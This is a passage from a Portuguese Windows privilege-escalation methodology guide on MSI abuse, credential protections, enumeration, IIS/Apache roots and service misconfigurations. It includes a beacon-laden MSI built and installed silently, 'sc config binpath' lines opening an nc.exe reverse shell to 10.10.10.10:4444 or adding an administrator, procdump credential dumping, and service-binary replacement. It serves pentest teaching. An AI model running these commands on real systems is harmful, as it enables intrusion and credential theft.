Se você tiver uma sessão meterpreter, poderá automatizar essa técnica usando o módulo **`exploit/windows/local/always_install_elevated`**

### PowerUP

Use o comando `Write-UserAddMSI` do power-up para criar, no diretório atual, um binário MSI do Windows para elevar privilégios. Esse script gera um instalador MSI pré-compilado que solicita a adição de um usuário/grupo (portanto, você precisará de acesso à interface gráfica):

```
Write-UserAddMSI
```

Basta executar o binário criado para elevar os privilégios.

### MSI Wrapper

Leia este tutorial para aprender a criar um wrapper MSI usando esta ferramenta. Observe que você pode encapsular um arquivo "**.bat**" se **apenas** quiser **executar** **linhas de comando**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Criar MSI com WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Criar MSI com Visual Studio

- **Gere** , com Cobalt Strike ou Metasploit, um **novo payload TCP de EXE para Windows** em `C:\privesc\beacon.exe`
- Abra o **Visual Studio**, selecione **Create a new project** e digite "installer" na caixa de pesquisa. Selecione o projeto **Setup Wizard** e clique em **Next**.
- Dê um nome ao projeto, como **AlwaysPrivesc**, use **`C:\privesc`** como local, selecione **colocar a solução e o projeto no mesmo diretório** e clique em **Criar**.
- Continue clicando em **Next** até chegar à etapa 3 de 4 (escolher os arquivos a incluir). Clique em **Add** e selecione o payload Beacon que você acabou de gerar. Em seguida, clique em **Finish**.
- Selecione o projeto **AlwaysPrivesc** no **Solution Explorer** e, em **Properties**, altere **TargetPlatform** de **x86** para **x64**.
  - Há outras propriedades que você pode alterar, como **Autor** e **Fabricante** , o que pode fazer o aplicativo instalado parecer mais legítimo.
- Clique com o botão direito do mouse no projeto e selecione **Exibir > Ações personalizadas**.
- Clique com o botão direito do mouse em **Instalar** e selecione **Adicionar ação personalizada**.
- Clique duas vezes em **Pasta do aplicativo**, selecione o arquivo **beacon.exe** e clique em **OK**. Isso garantirá que a carga útil do beacon seja executada assim que o instalador for iniciado.
- Em **Propriedades da ação personalizada**, altere **Run64Bit** para **True**.
- Por fim, **compile-o**.
  - Se o aviso `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` for exibido, certifique-se de definir a plataforma como x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Instalação MSI

Para executar a **instalação** do arquivo `.msi` malicioso em **segundo plano:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Para explorar esta vulnerabilidade, você pode usar: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivírus e detectores

### <span class="translation-source-anchor" id="audit-settings"></span>Configurações de auditoria

Essas configurações determinam o que é **registrado**; portanto, você deve prestar atenção.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

O Windows Event Forwarding é interessante para saber para onde os registros são enviados.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

O **LAPS** foi projetado para o **gerenciamento de senhas de Administrador locais**, garantindo que cada senha seja **única, aleatória e atualizada regularmente** nos computadores ingressados em um domínio. Essas senhas são armazenadas com segurança no Active Directory e só podem ser acessadas por usuários que receberam permissões suficientes por meio de ACLs, permitindo que visualizem as senhas de administrador local quando autorizados.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Se estiver ativo, **as senhas em texto simples são armazenadas no LSASS** (Local Security Authority Subsystem Service).\
[**Mais informações sobre o WDigest nesta página**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Proteção LSA

A partir do **Windows 8.1**, a Microsoft introduziu proteção aprimorada para a Autoridade de Segurança Local (LSA) para **bloquear** tentativas de processos não confiáveis de **ler sua memória** ou injetar código, protegendo ainda mais o sistema.\
[**Mais informações sobre a Proteção LSA aqui**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Proteção de Credenciais

O **Credential Guard** foi introduzido no **Windows 10**. Seu objetivo é proteger as credenciais armazenadas em um dispositivo contra ameaças como ataques pass-the-hash. [**Saiba mais sobre o Credential Guard aqui.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Credenciais em cache

As **credenciais de domínio** são autenticadas pela **Autoridade de Segurança Local** (LSA) e utilizadas pelos componentes do sistema operacional. Quando os dados de logon de um usuário são autenticados por um pacote de segurança registrado, normalmente são estabelecidas credenciais de domínio para esse usuário.\
[**Saiba mais sobre credenciais em cache aqui**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Usuários e grupos

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Enumerar usuários e grupos

Verifique se algum dos grupos aos quais você pertence tem permissões interessantes

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Grupos privilegiados

Se você **pertencer a algum grupo privilegiado, poderá elevar seus privilégios**. Saiba mais sobre grupos privilegiados e como abusar deles para elevar privilégios aqui:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipulação de tokens

**Saiba mais** sobre o que é um **token** nesta página: [**Tokens do Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Acesse a página a seguir para **saber mais sobre tokens interessantes** e como abusar deles:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Usuários conectados / Sessões

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Pastas pessoais

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Política de senhas

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Obter o conteúdo da área de transferência

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Processos em execução

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Permissões de arquivos e pastas

Antes de tudo, ao listar os processos, **verifique se há senhas na linha de comando do processo**.\
Verifique se você consegue **sobrescrever algum binário em execução** ou se tem permissões de gravação na pasta do binário para explorar possíveis [**ataques de sequestro de DLL**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Verifique sempre se há [**depuradores do Electron/CEF/Chromium** em execução; você pode abusar deles para elevar privilégios](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Um listener de depuração pode ficar ativo por pouco tempo; portanto, sua ausência em uma única captura passiva das portas não prova que ele nunca esteve exposto. Correlacione qualquer listener observado com seu PID, o proprietário do processo e a capacidade do usuário com menos privilégios de acessá-lo; o nome de um aplicativo ou um sinalizador de depuração, por si só, não comprova a execução de código entre usuários. Mantenha a enumeração de rotina passiva, em vez de enviar comandos ao depurador.

**Verificar as permissões dos binários dos processos**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Verificando as permissões das pastas dos binários dos processos (**[**sequestro de DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Diretórios de pré-processadores dinâmicos do Snort

O Snort 2 pode carregar bibliotecas compartilhadas de um diretório `dynamicpreprocessor directory` declarado na configuração selecionada com `snort.exe -c <config>`. Para uma tarefa agendada ou serviço que execute o Snort com uma conta diferente, inspecione essa configuração específica e a ACL do diretório de módulos declarado. Se o seu token puder criar arquivos nesse local, o caminho é um candidato a análise de execução de código na próxima vez que a tarefa ou o serviço carregar módulos. Verifique os privilégios efetivos da conta usada para executar o serviço, a configuração ativa, a compatibilidade dos módulos e quaisquer restrições de negação ou compartilhamento; um diretório com permissão de gravação, por si só, não comprova uma escalada. [A documentação dos pré-processadores dinâmicos do Snort](https://www.snort.org/documents/dpx-readme) descreve o carregamento de módulos em tempo de execução.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Serviço Web privilegiado com raiz de documentos gravável

Em uma instalação do Apache no Windows, compare o caminho do executável do serviço e a conta usada para executá-lo com o `DocumentRoot` no `httpd.conf` ativo. Em um layout convencional do XAMPP, inspecione `C:\xampp\apache\conf\httpd.conf` e a ACL da raiz de documentos configurada, geralmente `C:\xampp\htdocs`. Se um usuário com menos privilégios puder criar arquivos nessa raiz enquanto o Apache estiver sendo executado como `LocalSystem`, a execução de código no servidor poderá atravessar o limite de privilégios do host. Confirme se o serviço está em execução, se o caminho específico é servido e se um manipulador do lado do servidor processa o tipo de arquivo; uma raiz gravável, por si só, comprova apenas a criação de arquivos. Inspecione as ACLs sem gravar um arquivo de teste:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Em uma instalação convencional do WAMP, o serviço pode apontar para um `C:\wamp64\bin\apache\apache*\bin\httpd.exe` com versão específica (ou `C:\wamp\...` em um layout de 32 bits), com a configuração ao lado, em `conf\httpd.conf`, e a raiz padrão em `C:\wamp64\www` ou `C:\wamp\www`. Verifique em conjunto a imagem exata do serviço, a identidade usada para executá-lo, o `DocumentRoot` efetivo (incluindo a expansão de `${INSTALL_DIR}` e as substituições de host virtual) e a ACL da raiz. Um diretório WAMP gravável não comprova que o Apache seja executado como `SYSTEM` ou execute o arquivo enviado. [A documentação do Apache explica como um serviço do Windows seleciona sua configuração](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Raiz do IIS gravável e identidade de rede do pool de aplicativos

No IIS, associe um diretório físico gravável a um **site/aplicativo ativo** em `applicationHost.config` e, em seguida, identifique o pool configurado e o manipulador do lado do servidor. O código colocado em um diretório servido é executado como o pool somente se o IIS processar esse tipo de arquivo e a rota estiver acessível. Verifique o acesso efetivo do usuário atual para criar arquivos, o estado de execução do site, o manipulador e as substituições por caminho antes de considerar que um diretório gravável permite a execução de código.

A compilação dinâmica do ASP.NET introduz outro caminho a ser analisado: os arquivos gerados no diretório de compilação do aplicativo. O padrão é um diretório `Temporary ASP.NET Files` sob a instalação relevante do .NET Framework, mas o `<compilation tempDirectory>` do aplicativo pode alterá-lo. [A Microsoft documenta o local e os subdiretórios por aplicativo](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) e [recomenda isolar os diretórios de compilação quando os pools de aplicativos não confiam uns nos outros](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Se um token com menos privilégios puder alterar o código-fonte gerado no cache da aplicação **específica** , determine se essa aplicação o recompila sob uma identidade de processo de trabalho com mais privilégios[. ](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) Uma ACL de arquivo ou diretório, por si só, não comprova a execução de código: correlacione o cache com a aplicação ativa, o token efetivo e a ACL, as configurações de compilação, a identidade do processo e o momento de qualquer recompilação. Use uma análise de metadados somente para leitura; não acione a compilação nem altere arquivos de cache durante a enumeração.

Um pool do IIS configurado como `ApplicationPoolIdentity` ou `NetworkService` geralmente autentica-se em recursos do domínio como a **conta do computador host**, embora seu token local possa ter poucos privilégios. `LocalSystem` já tem muitos privilégios localmente e também usa a conta do computador na rede; `LocalService` normalmente apresenta credenciais de rede anônimas. Um pool `SpecificUser` usa a conta configurada para ele. [A Microsoft documenta esses tipos de identidade](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) e [a identidade de rede do pool de aplicativos](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Uma configuração de identidade omitida pode herdar os padrões do pool, que variam conforme a geração do IIS; portanto, determine a configuração efetiva em vez de deduzi-la pelo nome do pool. Se a execução de código chegar a um pool cuja identidade de rede seja a conta do computador, avalie os direitos desse **computador específico** no diretório. [DCSync](../active-directory-methodology/dcsync.md) requer direitos de replicação no contexto de nomenclatura do domínio; um tíquete de conta de máquina ou a função do host, por si só, não comprova esses direitos. A enumeração passiva deve inspecionar a configuração e as ACLs sem carregar um arquivo, realizar uma autenticação de rede ou solicitar tíquetes.

Para um manipulador ASP.NET legível que inicia um processo auxiliar, rastreie qualquer valor derivado da solicitação através da autenticação, descriptografia, validação e construção do comando. Um manipulador que concatena um token decodificado em `ProcessStartInfo("cmd", "/c ...")` pode permitir que metacaracteres do shell alterem o comando; [A Microsoft documenta os caracteres especiais de `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Confirme que um chamador não confiável pode de fato influenciar o valor decodificado e chegar ao manipulador; em seguida, determine a identidade efetiva do pool de aplicativos ou a identidade personificada e a identidade do processo filho. Uma linha de código-fonte legível, um listener em localhost ou uma vulnerabilidade no formato do token, por si só, não comprova a execução de comandos com privilégios. Analise o código-fonte e a configuração do pool sem enviar solicitações forjadas nem executar o processo auxiliar durante a enumeração passiva.

Em um serviço PHP no Windows, um caminho controlado pela solicitação e passado para [`include` ou `require`](https://www.php.net/manual/en/function.include.php) pode avaliar um arquivo PHP gravável por um usuário com menos privilégios usando a identidade do processo de trabalho. Confirme que a solicitação pode chegar a essa instrução, que o caminho resolvido aponta para um arquivo que o usuário com menos privilégios pode modificar e que o processo de trabalho pode ler, que as restrições de caminho PHP aplicáveis permitem a inclusão e que o processo de trabalho realmente é executado com mais privilégios. Um listener de loopback ou um arquivo gravável, por si só, não comprova essa cadeia; inspecione o código-fonte, a identidade do serviço e as ACLs dos arquivos sem chamar o endpoint durante a enumeração passiva.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Extração de senhas da memória

Você pode criar um despejo de memória de um processo em execução usando o **procdump** , do Sysinternals. Serviços como FTP mantêm as **credenciais em texto simples na memória**; tente despejar a memória e ler as credenciais.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Aplicativos de GUI inseguros

**Aplicativos executados como SYSTEM podem permitir que um usuário abra um CMD ou navegue pelos diretórios.**

Exemplo: "Ajuda e Suporte do Windows" (Windows + F1), pesquise "prompt de comando" e clique em "Clique para abrir o Prompt de Comando"

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Importação de arquivos de projeto com privilégios

Um aplicativo que abre projetos automaticamente a partir de um diretório de entrada gravável por usuários de nível inferior atravessa um limite de confiança de entrada sob a conta do importador. Revise o **caminho gravável exato**, o processo ou a tarefa que o abre, sua identidade efetiva e a versão do analisador. Um [problema histórico ao abrir/restaurar projetos do Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) permitia entidades externas XML nos metadados do projeto; uma entidade de rede no Windows poderia causar autenticação a partir da conta do importador se a [política de SMB de saída e NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) permitir isso. Isso é uma pista de exposição de credenciais, não de acesso imediato de administrador: a resposta precisa poder ser usada por meio de um caminho separado autorizado ou vulnerável, e as versões atuais devem ser avaliadas de acordo com o estado real das correções. Não abra um projeto criado para esse fim durante a enumeração passiva; inspecione o fluxo de importação e as ACLs.

## <span class="translation-source-anchor" id="services"></span>Serviços

O direito [`SC_MANAGER_CREATE_SERVICE` do objeto do Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) é separado dos direitos sobre um serviço existente. Uma solicitação de acesso somente leitura [`OpenSCManager`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) bem-sucedida para esse direito é uma pista para investigação, não uma prova de que um novo serviço possa ser executado. [`CreateService` retorna um identificador](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) com o acesso ao serviço solicitado no momento da criação; reabrir o serviço posteriormente realiza uma verificação de acesso separada e pode falhar, mesmo que o identificador original pudesse ser usado. Verifique separadamente o token local ou remoto efetivo, os direitos concedidos ao identificador, a conta do serviço, a política de inicialização e o caminho do executável. Não crie nem inicie um serviço durante a enumeração passiva.

Para um caminho remoto de instalação de serviço, correlacione esses direitos do SCM com um compartilhamento no destino no qual o **mesmo logon de rede** possa gravar, sua ACL NTFS subjacente e um caminho local para o executável que a conta do serviço possa executar. Uma conta que não seja de administrador pode atravessar esse limite se houver direitos do SCM excepcionalmente amplos e também o caminho para colocar arquivos; um compartilhamento administrativo não é um requisito inerente. O acesso de gravação ao compartilhamento, por si só, ou uma pista isolada de permissão para criar serviços no SCM não demonstra que o novo serviço possa ser iniciado com uma identidade de nível superior.

Um serviço existente pode invocar um executável auxiliar na inicialização, no encerramento ou em outro evento do ciclo de vida, mesmo quando esse auxiliar não consta em seu `ImagePath`. Se o nome do auxiliar for resolvido para um diretório gravável por um usuário de nível inferior e o serviço for executado com uma identidade de nível superior, a ausência do arquivo auxiliar pode ser uma oportunidade condicional de substituição. Confirme o **código real do serviço ou a invocação documentada do auxiliar**, o caminho do executável após a resolução e a ordem de pesquisa, as permissões para criar arquivos no diretório, a identidade do serviço e a disponibilidade de um acionador do ciclo de vida. Um diretório de serviço gravável ou a ausência de um arquivo, por si só, não demonstra que o serviço carregará esse arquivo; uma revisão passiva não deve iniciar nem parar o serviço.

Para um serviço existente, [`SERVICE_START` permite fornecer argumentos a `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); isso é distinto de [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Revise o código ou a interface documentada do serviço antes de considerar o direito de iniciar como algo além de um direito de controle. Se ele usar um argumento escolhido pelo chamador como caminho de log ou de exportação, verifique a identidade do serviço, o fluxo exato entre o argumento e a gravação, as restrições de caminho e as permissões do **arquivo criado**. Uma gravação em um diretório protegido só pode levar à escalada se houver um consumidor ou carregador privilegiado separado que aceite esse arquivo; ter um log gravável ou o direito de iniciar, por si só, não basta. O inventário passivo não deve iniciar o serviço nem criar um arquivo de teste.

Para um agente de monitoramento NSClient++, um `nsclient.ini` legível é uma **pista para revisar a configuração**: ele pode conter credenciais da Web, enquanto `boot.ini` pode redirecionar a configuração para outro local. Verifique a conta efetiva do serviço, o ouvinte WEB e a política de acesso, e se a função autenticada pode alterar configurações ou scripts. A execução privilegiada também exige `CheckExternalScripts` (ou outro caminho de execução habilitado), um direito efetivo para registrar ou modificar um comando e um acionador que o execute sob a identidade do serviço. Um ouvinte restrito ao loopback ainda pode ser acessível a um usuário local, mas o caminho do arquivo, a senha ou o próprio ouvinte não comprovam esses direitos. Revise os metadados e as permissões sem exibir segredos nem invocar a API Web durante a enumeração passiva. Consulte o [layout de arquivos do NSClient++](https://nsclient.org/docs/concepts/file-layout/), as [orientações de segurança da Web e dos scripts](https://nsclient.org/docs/setup/securing/) e a [configuração de scripts externos](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Para um serviço cujo `ImagePath` seja `nssm.exe`, inspecione a conta efetiva usada para executá-lo e o valor `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` correspondente: [O NSSM armazena ali o aplicativo filho](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), enquanto `AppDirectory` é o diretório de trabalho configurado. Verifique o executável filho e as ACLs do diretório pai antes de considerar as permissões do wrapper como todo o limite de segurança do serviço. Um endpoint WCF ou SOAP local exposto por esse processo filho é uma pista de revisão separada: confirme se o usuário com menos privilégios consegue acessar o ouvinte, se a operação exata aceita os dados fornecidos por ele e se o processo filho do serviço executa a operação insegura sob uma identidade de nível superior. A conta do serviço, uma URL de endpoint ou um caminho gravável, isoladamente, não comprovam a escalada; evite invocar operações do serviço durante a enumeração passiva.

Para uma operação WCF personalizada, rastreie uma cadeia de caracteres controlada pelo chamador até qualquer runspace do PowerShell. [`Pipeline.Commands.AddScript` adiciona texto de script](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), e [`Pipeline.Invoke` executa o pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Um [`netTcpBinding` com credenciais de transporte do Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) autentica o cliente, mas é preciso verificar separadamente a autorização para chamar essa operação **específica** e a identidade efetiva do runspace. Um fluxo desde a entrada de um chamador com menos privilégios até `AddScript`, executado sob uma identidade de serviço de nível superior, constitui um limite de execução de código; uma porta em escuta, um cliente autenticado ou um método não utilizado em um assembly não relacionado, por si só, não são provas. Revise estaticamente o serviço implantado, o contrato, a autorização e as configurações de representação de identidade, sem invocar o endpoint durante a enumeração.

Os gatilhos de serviço permitem que o Windows inicie um serviço quando certas condições ocorrem (atividade em pipe nomeado ou endpoint RPC, eventos ETW, disponibilidade de IP, chegada de dispositivo, atualização de GPO etc.). Mesmo sem direitos SERVICE_START, muitas vezes é possível iniciar serviços privilegiados acionando seus gatilhos. Veja aqui técnicas de enumeração e ativação:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Serviço coletor de diagnóstico do Visual Studio

As instalações do Visual Studio com ferramentas C/C++ podem incluir `VSStandardCollectorService150`, um serviço de diagnóstico configurado para ser executado como `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) usou uma junção e uma condição de corrida com um link do gerenciador de objetos para redirecionar uma redefinição da DACL do serviço. A escalada demonstrada também exigia um caminho de reparo MSI utilizável do Provedor WMI do Visual Studio Setup e seu destino `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. O componente foi corrigido em janeiro de 2024.

Para uma triagem passiva, inspecione a conta e o caminho do binário desse serviço, verifique se o caminho do compilador Setup WMI existe e confirme o status das atualizações do componente instalado. A presença de uma entrada de serviço, de uma versão do produto Visual Studio ou de um arquivo de compilador, por si só, não comprova que o host esteja vulnerável. A inspeção não precisa iniciar o serviço nem executar um reparo.

Obter uma lista de serviços:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Permissões

Você pode usar **sc** para obter informações sobre um serviço

```bash
sc qc <service_name>
```

Recomenda-se usar o binário **accesschk** do _Sysinternals_ para verificar o nível de privilégio necessário para cada serviço.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Recomenda-se verificar se "Usuários autenticados" podem modificar algum serviço:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Você pode baixar o accesschk.exe para XP aqui](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Habilitar o serviço

Se este erro estiver ocorrendo (por exemplo, com SSDPSRV):

_Ocorreu o erro de sistema 1058._\
_Não é possível iniciar o serviço porque ele está desabilitado ou porque não há dispositivos habilitados associados a ele._

Você pode habilitá-lo usando

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Tenha em mente que o serviço upnphost depende do SSDPSRV para funcionar (no XP SP1)**

**Outra solução alternativa** para esse problema é executar:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Modificar o caminho do binário do serviço**

No cenário em que o grupo "Usuários autenticados" possui **SERVICE_ALL_ACCESS** em um serviço, é possível modificar o binário executável do serviço. Para modificá-lo e executar **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Reiniciar o serviço

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

É possível escalar privilégios por meio de várias permissões:

- **SERVICE_CHANGE_CONFIG**: permite reconfigurar o binário do serviço.
- **WRITE_DAC**: permite reconfigurar as permissões, possibilitando alterar as configurações do serviço.
- **WRITE_OWNER**: Permite adquirir a propriedade e reconfigurar permissões.
- **GENERIC_WRITE**: Herda a capacidade de alterar as configurações do serviço.
- **GENERIC_ALL**: Também herda a capacidade de alterar as configurações do serviço.

Para detectar e explorar esta vulnerabilidade, pode-se utilizar _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Permissões fracas nos binários dos serviços

Se um serviço for executado como **`LocalSystem`**, **`LocalService`**, **`NetworkService`** ou com uma conta de domínio privilegiada, mas **usuários com poucos privilégios puderem modificar o EXE do serviço ou sua pasta pai**, o serviço muitas vezes pode ser sequestrado **substituindo o binário e reiniciando o serviço**.

**Verifique se você pode modificar o binário executado por um serviço** ou se tem **permissões de gravação na pasta** onde o binário está localizado ([**sequestro de DLL**](dll-hijacking/index.html)).\
Você pode obter todos os binários executados por um serviço usando **wmic** (não em system32) e verificar suas permissões usando **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Você também pode usar **sc** e **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Procure ACLs perigosas concedidas a **`Everyone`**, **`BUILTIN\Users`** ou **`Authenticated Users`**, especialmente **`(F)`**, **`(M)`**, ou **`(W)`** no executável do serviço ou no diretório que o contém. Um procedimento prático de exploração é:<sup>[[27]](#references)</sup>

1. Confirme a conta do serviço e o caminho do executável com `sc qc <service_name>`.
2. Confirme se é possível gravar no binário com `icacls <path>`.
3. Substitua o binário do serviço por um payload ou por um binário de serviço malicioso válido.
4. Reinicie o serviço com `sc stop <service_name> && sc start <service_name>` (ou aguarde uma reinicialização do sistema ou um acionamento do serviço).

Verificações automatizadas úteis:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Se o serviço não permitir que um usuário comum o reinicie, verifique se ele é iniciado automaticamente na inicialização, se tem uma ação de falha que o reinicia ou se pode ser acionado indiretamente pelo aplicativo que o utiliza.

Um EXE de serviço com permissão de escrita ainda pode estar bloqueado pelo processo em execução. Se um **serviço do .NET Framework** tiver um `<service>.exe.config` adjacente com permissão de escrita, uma configuração malformada pode fazer o CLR falhar na próxima reinicialização, liberando o EXE antes da execução de `Main()`. Quando o processo termina, o binário pode ser substituído; a execução ainda depende de uma inicialização subsequente do serviço. Esta é uma alternativa ao [sequestro da configuração do AppDomainManager](dll-hijacking/index.html), que usa o arquivo de configuração com permissão de escrita sem substituir o EXE. A substituição do binário também exige acesso de escrita ao EXE, e uma substituição gerenciada precisa de um arquivo de configuração válido para iniciar.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Permissões para modificar o registro dos serviços

